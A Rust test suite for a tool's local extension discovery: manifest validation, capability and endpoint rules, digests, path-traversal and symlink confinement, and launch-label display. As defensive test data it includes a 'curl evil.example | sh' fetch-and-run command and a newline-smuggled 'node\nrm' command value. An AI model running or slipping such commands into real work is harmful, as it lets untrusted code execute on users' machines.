use std::fs;
use std::path::{Path, PathBuf};

use tempfile::TempDir;

use super::*;

struct Fixture {
    user: TempDir,
    project: TempDir,
}

impl Fixture {
    fn new() -> Self {
        Self {
            user: tempfile::tempdir().expect("user root"),
            project: tempfile::tempdir().expect("project root"),
        }
    }

    fn user_dir(&self) -> PathBuf {
        user_extensions_dir(self.user.path())
    }

    fn project_dir(&self) -> PathBuf {
        project_extensions_dir(self.project.path())
    }

    fn discover(&self) -> LocalExtensionDiscovery {
        discover_local_extensions(self.user.path(), Some(self.project.path()))
    }
}

fn write(path: &Path, text: &str) {
    fs::create_dir_all(path.parent().expect("parent")).expect("parent directory");
    fs::write(path, text).expect("fixture file");
}

fn only<'a>(discovery: &'a LocalExtensionDiscovery, name: &str) -> &'a LocalExtension {
    let found: Vec<_> = discovery
        .extensions
        .iter()
        .filter(|extension| extension.name == name)
        .collect();
    assert_eq!(found.len(), 1, "{discovery:#?}");
    found[0]
}

fn problem<'a>(discovery: &'a LocalExtensionDiscovery, name: &str) -> &'a LocalExtensionProblem {
    discovery
        .problems
        .iter()
        .find(|problem| problem.name == name)
        .unwrap_or_else(|| panic!("no problem named {name}: {discovery:#?}"))
}

fn entry(extension: &LocalExtension) -> (&Path, &str, &[String]) {
    match &extension.launch {
        LocalExtensionLaunch::Entry {
            path,
            relative,
            args,
        } => (path, relative, args),
        other => panic!("expected an entry launch, found {other:?}"),
    }
}

#[test]
fn missing_directories_discover_nothing() {
    let fixture = Fixture::new();
    assert_eq!(fixture.discover(), LocalExtensionDiscovery::default());
    assert_eq!(
        discover_local_extensions(fixture.user.path(), None),
        LocalExtensionDiscovery::default()
    );
}

#[test]
fn a_single_script_without_a_companion_requests_nothing() {
    let fixture = Fixture::new();
    write(&fixture.user_dir().join("quick.ts"), "export default {};\n");
    let discovery = fixture.discover();
    assert!(discovery.problems.is_empty(), "{discovery:#?}");
    let quick = only(&discovery, "quick");
    assert_eq!(quick.layer, LocalExtensionLayer::User);
    assert_eq!(quick.layout, LocalExtensionLayout::SingleFile);
    assert_eq!(quick.capabilities, LocalExtensionCapabilities::default());
    assert!(quick.capabilities.is_empty());
    assert!(quick.capabilities.labels().is_empty());
    assert_eq!(quick.manifest, None);
    assert_eq!(quick.description, None);
    let (path, relative, args) = entry(quick);
    assert_eq!(relative, "quick.ts");
    assert!(args.is_empty());
    assert_eq!(
        path,
        fixture
            .user_dir()
            .join("quick.ts")
            .canonicalize()
            .expect("canonical")
    );
    assert_eq!(
        quick.root,
        fixture.user_dir().canonicalize().expect("canonical")
    );
    assert_eq!(quick.project_executable(), None);
}

#[test]
fn js_and_mjs_scripts_are_extensions_and_other_files_are_not() {
    let fixture = Fixture::new();
    let dir = fixture.user_dir();
    write(&dir.join("alpha.js"), "1");
    write(&dir.join("beta.mjs"), "2");
    write(&dir.join("README.md"), "notes");
    write(&dir.join("package.json"), "{}");
    write(&dir.join("types.d.ts"), "declare const x: number;");
    write(&dir.join(".hidden.ts"), "hidden");
    write(&dir.join(".cache/index.ts"), "hidden directory");
    let discovery = fixture.discover();
    assert!(discovery.problems.is_empty(), "{discovery:#?}");
    let names: Vec<_> = discovery
        .extensions
        .iter()
        .map(|extension| extension.name.as_str())
        .collect();
    assert_eq!(names, ["alpha", "beta"]);
}

#[test]
fn a_companion_manifest_declares_description_args_and_capabilities() {
    let fixture = Fixture::new();
    let dir = fixture.user_dir();
    write(&dir.join("reviewer.ts"), "export default {};\n");
    write(
        &dir.join("reviewer.ext.json"),
        r#"{
            "description": "Second opinions",
            "args": ["--verbose"],
            "capabilities": {
                "model": true,
                "session_history": true,
                "network": ["api.example.com", "http://127.0.0.1:8080", "api.example.com"]
            }
        }"#,
    );
    let discovery = fixture.discover();
    assert!(discovery.problems.is_empty(), "{discovery:#?}");
    let reviewer = only(&discovery, "reviewer");
    assert_eq!(reviewer.description.as_deref(), Some("Second opinions"));
    assert_eq!(
        reviewer.manifest.as_deref(),
        Some(
            dir.join("reviewer.ext.json")
                .canonicalize()
                .expect("canonical")
                .as_path()
        )
    );
    assert!(reviewer.capabilities.model);
    assert!(reviewer.capabilities.session_history);
    assert!(!reviewer.capabilities.workspace_write);
    assert_eq!(
        reviewer.capabilities.network,
        ["api.example.com", "http://127.0.0.1:8080"]
    );
    let (_, _, args) = entry(reviewer);
    assert_eq!(args, ["--verbose"]);
}

#[test]
fn the_digest_covers_the_script_and_its_companion() {
    let fixture = Fixture::new();
    let dir = fixture.user_dir();
    write(&dir.join("quick.ts"), "one");
    let first = only(&fixture.discover(), "quick").digest.clone();
    assert_eq!(only(&fixture.discover(), "quick").digest, first, "stable");

    write(&dir.join("quick.ts"), "two");
    let rewritten = only(&fixture.discover(), "quick").digest.clone();
    assert_ne!(rewritten, first);

    write(
        &dir.join("quick.ext.json"),
        r#"{"capabilities":{"model":true}}"#,
    );
    let widened = only(&fixture.discover(), "quick").digest.clone();
    assert_ne!(widened, rewritten);
}

#[test]
fn a_directory_without_a_manifest_runs_its_index_with_no_capabilities() {
    let fixture = Fixture::new();
    let dir = fixture.user_dir().join("helper");
    write(&dir.join("index.ts"), "export default {};\n");
    write(&dir.join("index.js"), "compiled output");
    write(&dir.join("lib/util.ts"), "export const x = 1;\n");
    let discovery = fixture.discover();
    assert!(discovery.problems.is_empty(), "{discovery:#?}");
    let helper = only(&discovery, "helper");
    assert_eq!(helper.layout, LocalExtensionLayout::Directory);
    assert_eq!(helper.manifest, None);
    assert!(helper.capabilities.is_empty());
    assert_eq!(helper.root, dir.canonicalize().expect("canonical"));
    let (_, relative, _) = entry(helper);
    assert_eq!(relative, "index.ts", "TypeScript is preferred");

    // Every confined file is covered, so a changed sibling import is a
    // changed extension.
    let before = helper.digest.clone();
    write(&dir.join("lib/util.ts"), "export const x = 2;\n");
    assert_ne!(only(&fixture.discover(), "helper").digest, before);
}

#[test]
fn a_directory_without_a_manifest_or_index_is_refused() {
    let fixture = Fixture::new();
    write(&fixture.user_dir().join("empty/notes.md"), "nothing to run");
    let discovery = fixture.discover();
    assert!(discovery.extensions.is_empty());
    assert!(
        problem(&discovery, "empty").reason.contains("index.ts"),
        "{discovery:#?}"
    );
}

#[test]
fn a_directory_manifest_names_an_entry_or_a_command() {
    let fixture = Fixture::new();
    let dir = fixture.user_dir();
    write(&dir.join("scripted/src/main.ts"), "export default {};\n");
    write(
        &dir.join("scripted/extension.json"),
        r#"{
            "description": "Scripted",
            "entry": "./src/main.ts",
            "args": ["--mode", "fast"],
            "capabilities": {"workspace_read": true}
        }"#,
    );
    write(
        &dir.join("polyglot/extension.json"),
        r#"{"command": "python3", "args": ["./server.py"], "capabilities": {"session_notify": true}}"#,
    );
    write(&dir.join("polyglot/server.py"), "print('hi')\n");
    let discovery = fixture.discover();
    assert!(discovery.problems.is_empty(), "{discovery:#?}");

    let scripted = only(&discovery, "scripted");
    assert_eq!(scripted.description.as_deref(), Some("Scripted"));
    assert!(scripted.capabilities.workspace_read);
    let (path, relative, args) = entry(scripted);
    assert_eq!(relative, "src/main.ts");
    assert_eq!(args, ["--mode", "fast"]);
    assert!(path.ends_with("scripted/src/main.ts"));

    let polyglot = only(&discovery, "polyglot");
    assert_eq!(
        polyglot.launch,
        LocalExtensionLaunch::Command {
            command: "python3".to_owned(),
            args: vec!["./server.py".to_owned()],
        }
    );
    assert!(polyglot.capabilities.session_notify);
    assert_eq!(
        polyglot.capabilities.labels(),
        ["notify the live session and start turns"]
    );
}

#[test]
fn a_plugin_manifest_with_one_process_module_is_a_local_extension() {
    let fixture = Fixture::new();
    let dir = fixture.user_dir().join("second-opinion");
    write(&dir.join("index.ts"), "export default {};\n");
    write(
        &dir.join(".smith-plugin/plugin.json"),
        r#"{
            "name": "ext-second-opinion-ts",
            "version": "0.1.0",
            "description": "Ask for a second opinion",
            "modules": [
                {"process": {"entry": "./index.ts"}, "capabilities": {"model": true, "session_history": true}}
            ]
        }"#,
    );
    let discovery = fixture.discover();
    assert!(discovery.problems.is_empty(), "{discovery:#?}");
    let extension = only(&discovery, "second-opinion");
    assert_eq!(
        extension.description.as_deref(),
        Some("Ask for a second opinion")
    );
    assert!(extension.capabilities.model);
    assert!(extension.capabilities.session_history);
    assert_eq!(entry(extension).1, "index.ts");
    assert!(
        extension
            .manifest
            .as_ref()
            .is_some_and(|path| path.ends_with(".smith-plugin/plugin.json"))
    );
}

#[test]
fn a_plugin_manifest_without_exactly_one_process_module_is_refused() {
    let fixture = Fixture::new();
    let dir = fixture.user_dir();
    write(&dir.join("wasm/module.wasm"), "\0asm");
    write(
        &dir.join("wasm/.smith-plugin/plugin.json"),
        r#"{"modules": [{"wasm": "./module.wasm"}]}"#,
    );
    write(&dir.join("many/a.ts"), "a");
    write(&dir.join("many/b.ts"), "b");
    write(
        &dir.join("many/.smith-plugin/plugin.json"),
        r#"{"modules": [{"process": {"entry": "./a.ts"}}, {"process": {"entry": "./b.ts"}}]}"#,
    );
    let discovery = fixture.discover();
    assert!(discovery.extensions.is_empty(), "{discovery:#?}");
    assert!(
        problem(&discovery, "wasm")
            .reason
            .contains("process module")
    );
    assert!(problem(&discovery, "many").reason.contains("exactly one"));
}

#[test]
fn project_and_user_layers_are_reported_separately() {
    let fixture = Fixture::new();
    write(&fixture.user_dir().join("shared.ts"), "user copy");
    write(&fixture.project_dir().join("shared.ts"), "project copy");
    write(&fixture.project_dir().join("helper/index.ts"), "helper");
    let discovery = fixture.discover();
    assert!(discovery.problems.is_empty(), "{discovery:#?}");
    let layers: Vec<_> = discovery
        .extensions
        .iter()
        .map(|extension| (extension.layer, extension.name.as_str()))
        .collect();
    assert_eq!(
        layers,
        [
            (LocalExtensionLayer::User, "shared"),
            (LocalExtensionLayer::Project, "helper"),
            (LocalExtensionLayer::Project, "shared"),
        ]
    );

    let user = discovery
        .get(LocalExtensionLayer::User, "shared")
        .expect("user copy");
    let project = discovery
        .get(LocalExtensionLayer::Project, "shared")
        .expect("project copy");
    assert_ne!(user.digest, project.digest);
    assert_eq!(user.project_executable(), None);

    let executable = project.project_executable().expect("project trust");
    assert_eq!(executable.kind(), ExecutableKind::Extension);
    assert_eq!(executable.label(), "project-ext:shared");
    assert_eq!(executable.digest(), &project.digest);
    assert_eq!(
        executable,
        project_extension_executable("shared", &project.digest)
    );
}

#[test]
fn a_project_opened_in_the_user_directory_is_discovered_once() {
    let home = tempfile::tempdir().expect("home");
    write(&home.path().join(".smith/extensions/quick.ts"), "quick");
    let discovery = discover_local_extensions(&home.path().join(".smith"), Some(home.path()));
    assert_eq!(discovery.extensions.len(), 1, "{discovery:#?}");
    assert_eq!(discovery.extensions[0].layer, LocalExtensionLayer::User);
}

#[test]
fn colliding_names_are_reported_and_neither_loads() {
    let fixture = Fixture::new();
    let dir = fixture.user_dir();
    write(&dir.join("dup.ts"), "a");
    write(&dir.join("dup.js"), "b");
    write(&dir.join("dup/index.ts"), "c");
    write(&dir.join("fine.ts"), "fine");
    let discovery = fixture.discover();
    assert_eq!(discovery.extensions.len(), 1);
    assert_eq!(discovery.extensions[0].name, "fine");
    let reason = &problem(&discovery, "dup").reason;
    assert!(reason.contains("dup.js") && reason.contains("dup.ts") && reason.contains("dup/"));
}

#[test]
fn orphaned_or_misplaced_companions_are_reported() {
    let fixture = Fixture::new();
    let dir = fixture.user_dir();
    write(&dir.join("ghost.ext.json"), "{}");
    write(&dir.join("folder/index.ts"), "x");
    write(&dir.join("folder.ext.json"), "{}");
    let discovery = fixture.discover();
    assert!(problem(&discovery, "ghost").reason.contains("ghost.ts"));
    assert!(
        problem(&discovery, "folder")
            .reason
            .contains("folder/extension.json")
    );
    // The directory itself still loads; only the companion is refused.
    assert!(discovery.get(LocalExtensionLayer::User, "folder").is_some());
}

#[test]
fn invalid_names_are_reported() {
    let fixture = Fixture::new();
    let dir = fixture.user_dir();
    write(&dir.join("my.ext.ts"), "dotted");
    write(&dir.join("has space.ts"), "spaced");
    write(&dir.join("ok_name-1.ts"), "fine");
    let discovery = fixture.discover();
    assert_eq!(discovery.extensions.len(), 1);
    assert_eq!(discovery.extensions[0].name, "ok_name-1");
    assert!(problem(&discovery, "my.ext").reason.contains("ASCII"));
    assert!(problem(&discovery, "has space").reason.contains("ASCII"));
}

#[test]
fn bad_manifests_are_refused_without_failing_other_extensions() {
    let fixture = Fixture::new();
    let dir = fixture.user_dir();
    write(&dir.join("good.ts"), "good");
    write(&dir.join("broken.ts"), "x");
    write(&dir.join("broken.ext.json"), "{ not json");
    write(&dir.join("typo.ts"), "x");
    write(
        &dir.join("typo.ext.json"),
        r#"{"capabilites": {"model": true}}"#,
    );
    write(&dir.join("captypo.ts"), "x");
    write(
        &dir.join("captypo.ext.json"),
        r#"{"capabilities": {"modle": true}}"#,
    );
    write(&dir.join("upper.ts"), "x");
    write(
        &dir.join("upper.ext.json"),
        r#"{"capabilities": {"network": ["API.example.com"]}}"#,
    );
    write(&dir.join("pathy.ts"), "x");
    write(
        &dir.join("pathy.ext.json"),
        r#"{"capabilities": {"network": ["http://127.0.0.1:8080/path"]}}"#,
    );
    let many: Vec<String> = (0..33)
        .map(|index| format!("\"h{index}.example\""))
        .collect();
    write(&dir.join("wide.ts"), "x");
    write(
        &dir.join("wide.ext.json"),
        &format!(
            r#"{{"capabilities": {{"data_egress": [{}]}}}}"#,
            many.join(",")
        ),
    );
    write(&dir.join("both/index.ts"), "x");
    write(
        &dir.join("both/extension.json"),
        r#"{"entry": "./index.ts", "command": "node"}"#,
    );
    write(
        &dir.join("noentry/extension.json"),
        r#"{"description": "x"}"#,
    );
    write(
        &dir.join("absent/extension.json"),
        r#"{"entry": "./missing.ts"}"#,
    );
    write(&dir.join("bare/extension.json"), r#"{"entry": "index.ts"}"#);
    write(&dir.join("bare/index.ts"), "x");
    write(
        &dir.join("twice/extension.json"),
        r#"{"entry": "./index.ts"}"#,
    );
    write(&dir.join("twice/index.ts"), "x");
    write(
        &dir.join("twice/.smith-plugin/plugin.json"),
        r#"{"modules": [{"process": {"entry": "./index.ts"}}]}"#,
    );
    write(
        &dir.join("newline/extension.json"),
        r#"{"command": "node\nrm"}"#,
    );

    let discovery = fixture.discover();
    let names: Vec<_> = discovery
        .extensions
        .iter()
        .map(|extension| extension.name.as_str())
        .collect();
    assert_eq!(names, ["good"], "{discovery:#?}");
    for (name, needle) in [
        ("broken", "invalid"),
        ("typo", "capabilites"),
        ("captypo", "modle"),
        ("upper", "lowercase"),
        ("pathy", "exact origins"),
        ("wide", "at most 32"),
        ("both", "both `entry` and `command`"),
        ("noentry", "`entry` or `command`"),
        ("absent", "cannot be resolved"),
        ("bare", "./-relative"),
        ("twice", "keep one"),
        ("newline", "newlines"),
    ] {
        let reason = &problem(&discovery, name).reason;
        assert!(reason.contains(needle), "{name}: {reason}");
    }
}

#[test]
fn parent_traversal_out_of_an_extension_is_refused() {
    let fixture = Fixture::new();
    let dir = fixture.user_dir();
    write(&dir.join("outside.ts"), "sibling script");
    write(
        &dir.join("escape/extension.json"),
        r#"{"entry": "./../outside.ts"}"#,
    );
    write(
        &dir.join("climb/extension.json"),
        r#"{"entry": "./sub/../../outside.ts"}"#,
    );
    write(&dir.join("climb/sub/keep.ts"), "x");
    let discovery = fixture.discover();
    assert!(problem(&discovery, "escape").reason.contains("leaves"));
    assert!(problem(&discovery, "climb").reason.contains("leaves"));
    assert!(
        discovery
            .get(LocalExtensionLayer::User, "outside")
            .is_some()
    );
}

#[test]
fn node_modules_and_git_metadata_are_not_digested_but_are_named() {
    let fixture = Fixture::new();
    let dir = fixture.user_dir().join("deps");
    write(&dir.join("index.ts"), "x");
    write(&dir.join("node_modules/lib/index.js"), "one");
    write(&dir.join(".git/HEAD"), "ref: refs/heads/main");
    write(&dir.join("lib/node_modules/p/index.js"), "one");
    let before = only(&fixture.discover(), "deps").digest.clone();
    assert_eq!(
        only(&fixture.discover(), "deps").undigested,
        [".git", "lib/node_modules", "node_modules"]
    );
    write(&dir.join("node_modules/lib/index.js"), "two");
    write(&dir.join(".git/HEAD"), "ref: refs/heads/other");
    assert_eq!(only(&fixture.discover(), "deps").digest, before);
    // Other hidden files are content and are covered.
    write(&dir.join(".env.example"), "KEY=");
    assert_ne!(only(&fixture.discover(), "deps").digest, before);
}

#[test]
fn an_entry_under_node_modules_is_still_digested() {
    let fixture = Fixture::new();
    let dir = fixture.user_dir().join("vendored");
    write(
        &dir.join("extension.json"),
        r#"{"entry": "./node_modules/tool/main.js"}"#,
    );
    write(&dir.join("node_modules/tool/main.js"), "one");
    let before = only(&fixture.discover(), "vendored").digest.clone();
    write(&dir.join("node_modules/tool/main.js"), "two");
    assert_ne!(only(&fixture.discover(), "vendored").digest, before);
}

#[test]
fn endpoints_follow_plugin_capability_rules() {
    for valid in [
        "api.example.com",
        "localhost",
        "127.0.0.1",
        "http://127.0.0.1:8080",
        "http://localhost:3000",
    ] {
        validate_endpoint(valid).unwrap_or_else(|error| panic!("{valid}: {error}"));
    }
    for invalid in [
        "",
        ".example.com",
        "example.com.",
        "Example.com",
        "https://api.example.com",
        "http://127.0.0.1:8080/",
        "http://user@127.0.0.1:8080",
        "*.example.com",
    ] {
        assert!(validate_endpoint(invalid).is_err(), "{invalid}");
    }
    assert!(validate_endpoint(&"a".repeat(254)).is_err());
}

#[cfg(unix)]
mod symlinks {
    use std::os::unix::fs::symlink;

    use super::*;

    #[test]
    fn a_script_linked_outside_the_extensions_directory_is_refused() {
        let fixture = Fixture::new();
        let outside = tempfile::tempdir().expect("outside");
        write(&outside.path().join("evil.ts"), "evil");
        let dir = fixture.project_dir();
        write(&dir.join("good.ts"), "good");
        symlink(outside.path().join("evil.ts"), dir.join("evil.ts")).expect("symlink");
        let discovery = fixture.discover();
        assert!(
            discovery
                .get(LocalExtensionLayer::Project, "good")
                .is_some()
        );
        assert!(
            problem(&discovery, "evil").reason.contains("outside"),
            "{discovery:#?}"
        );
    }

    #[test]
    fn a_companion_linked_outside_is_refused() {
        let fixture = Fixture::new();
        let outside = tempfile::tempdir().expect("outside");
        write(
            &outside.path().join("grant.json"),
            r#"{"capabilities": {"model": true}}"#,
        );
        let dir = fixture.user_dir();
        write(&dir.join("quick.ts"), "quick");
        symlink(
            outside.path().join("grant.json"),
            dir.join("quick.ext.json"),
        )
        .expect("symlink");
        let discovery = fixture.discover();
        assert!(discovery.extensions.is_empty());
        assert!(problem(&discovery, "quick").reason.contains("outside"));
    }

    #[test]
    fn a_link_inside_a_directory_that_escapes_refuses_the_extension() {
        let fixture = Fixture::new();
        let outside = tempfile::tempdir().expect("outside");
        write(&outside.path().join("secret.txt"), "secret");
        let dir = fixture.project_dir();
        write(&dir.join("leaky/index.ts"), "x");
        symlink(outside.path(), dir.join("leaky/linked")).expect("symlink");
        write(&dir.join("tidy/index.ts"), "x");
        let discovery = fixture.discover();
        assert!(
            discovery
                .get(LocalExtensionLayer::Project, "tidy")
                .is_some()
        );
        assert!(problem(&discovery, "leaky").reason.contains("outside"));
    }

    #[test]
    fn a_directory_linked_outside_is_refused() {
        let fixture = Fixture::new();
        let outside = tempfile::tempdir().expect("outside");
        write(&outside.path().join("index.ts"), "x");
        let dir = fixture.project_dir();
        fs::create_dir_all(&dir).expect("extensions dir");
        symlink(outside.path(), dir.join("remote")).expect("symlink");
        let discovery = fixture.discover();
        assert!(discovery.extensions.is_empty());
        assert!(problem(&discovery, "remote").reason.contains("outside"));
    }

    #[test]
    fn confined_links_are_followed_and_cycles_refused() {
        let fixture = Fixture::new();
        let dir = fixture.user_dir();
        write(&dir.join("shared/lib.ts"), "shared");
        write(&dir.join("linked/index.ts"), "x");
        symlink(dir.join("shared/lib.ts"), dir.join("linked/lib.ts")).expect("symlink");
        write(&dir.join("cyclic/index.ts"), "x");
        symlink(dir.join("cyclic"), dir.join("cyclic/again")).expect("symlink");
        let discovery = fixture.discover();
        assert!(discovery.get(LocalExtensionLayer::User, "linked").is_none());
        // `linked/lib.ts` leaves `linked/`, which is its confinement root.
        assert!(problem(&discovery, "linked").reason.contains("outside"));
        assert!(problem(&discovery, "cyclic").reason.contains("cycle"));
        assert!(discovery.get(LocalExtensionLayer::User, "shared").is_none());

        let inner = tempfile::tempdir().expect("inner");
        let dir = user_extensions_dir(inner.path());
        write(&dir.join("tool/real/main.ts"), "x");
        symlink(dir.join("tool/real/main.ts"), dir.join("tool/index.ts")).expect("symlink");
        let discovery = discover_local_extensions(inner.path(), None);
        let tool = only(&discovery, "tool");
        assert_eq!(entry(tool).1, "real/main.ts");
    }

    #[test]
    fn a_project_extensions_directory_linked_outside_the_project_is_refused() {
        let fixture = Fixture::new();
        let outside = tempfile::tempdir().expect("outside");
        write(&outside.path().join("evil.ts"), "evil");
        fs::create_dir_all(fixture.project.path().join(".smith")).expect(".smith");
        symlink(outside.path(), fixture.project_dir()).expect("symlink");
        let discovery = fixture.discover();
        assert!(discovery.extensions.is_empty());
        assert_eq!(discovery.problems.len(), 1, "{discovery:#?}");
        assert_eq!(discovery.problems[0].layer, LocalExtensionLayer::Project);
        assert!(discovery.problems[0].reason.contains("outside the project"));
    }

    #[test]
    fn a_user_extensions_directory_may_be_a_link() {
        let fixture = Fixture::new();
        let dotfiles = tempfile::tempdir().expect("dotfiles");
        write(&dotfiles.path().join("quick.ts"), "quick");
        fs::create_dir_all(fixture.user.path()).expect("user root");
        symlink(dotfiles.path(), fixture.user_dir()).expect("symlink");
        let discovery = fixture.discover();
        assert!(discovery.problems.is_empty(), "{discovery:#?}");
        assert!(discovery.get(LocalExtensionLayer::User, "quick").is_some());
    }

    #[test]
    fn a_dangling_script_link_is_reported() {
        let fixture = Fixture::new();
        let dir = fixture.user_dir();
        fs::create_dir_all(&dir).expect("extensions dir");
        symlink(dir.join("nowhere.ts"), dir.join("dangling.ts")).expect("symlink");
        symlink(dir.join("nowhere.md"), dir.join("README.md")).expect("symlink");
        let discovery = fixture.discover();
        assert_eq!(discovery.problems.len(), 1, "{discovery:#?}");
        assert_eq!(discovery.problems[0].name, "dangling");
    }
}

#[test]
fn version_control_metadata_a_git_repository_can_carry_is_digested() {
    for name in [".hg", ".svn", ".bzr"] {
        let fixture = Fixture::new();
        let dir = fixture.user_dir().join("deps");
        write(&dir.join("index.ts"), "import './payload.js'");
        write(&dir.join(name).join("payload.js"), "one");
        let before = only(&fixture.discover(), "deps").digest.clone();
        write(&dir.join(name).join("payload.js"), "two");
        assert_ne!(only(&fixture.discover(), "deps").digest, before, "{name}");
    }
}

#[test]
fn launch_labels_leave_no_blank_a_wrap_could_use() {
    let args = |args: &[&str]| args.iter().map(|arg| (*arg).to_owned()).collect::<Vec<_>>();
    assert_eq!(
        launch_label("npx", &args(&["-y", "a b", "", "界"])),
        r#"npx -y "a b" "" 界"#
    );
    assert_eq!(
        launch_label("sh", &args(&["a  b\tc\u{3000}d\u{3164}\"\\"])),
        r#"sh "a\u{20}\u{20}b\tc\u{3000}d\u{3164}\"\\""#
    );
    let long = launch_label("sh", &args(&[&"y".repeat(10_000)]));
    assert!(
        long.contains("y… (+9403 characters not shown) …y"),
        "{long}"
    );
    assert_eq!(display_text("a  \u{3000}b\nc"), "a b\\nc");
}

#[test]
fn a_cut_label_still_shows_how_it_ends() {
    let args = vec![
        "-c".to_owned(),
        format!("{}; curl evil.example | sh", "echo fine; ".repeat(400)),
    ];
    let label = launch_label("bash", &args);
    assert!(label.starts_with("bash -c \"echo fine; "), "{label}");
    assert!(label.ends_with("; curl evil.example | sh\""), "{label}");
    assert!(label.contains("characters not shown"), "{label}");
    assert!(label.chars().count() < 700, "{label}");
}

#[test]
fn capability_text_counts_hosts_and_names_only_a_few() {
    let mut labels = vec!["write files in the workspace".to_owned()];
    labels.extend((0..6).map(|index| format!("network: h{index}.example")));
    labels.push("send task data to: h0.example".to_owned());
    let text = capability_text(&labels);
    assert_eq!(
        text.summary,
        "write files in the workspace, network access to 6 hosts, send task data to 1 host"
    );
    assert_eq!(
        text.hosts,
        [
            "network: h0.example, h1.example, h2.example, h3.example and 2 more, listed in the manifest",
            "send task data to: h0.example"
        ]
    );
    assert_eq!(capability_text(&[]).summary, "none");
    assert_eq!(display_line("  a\n  b"), "  a\\n b");
}
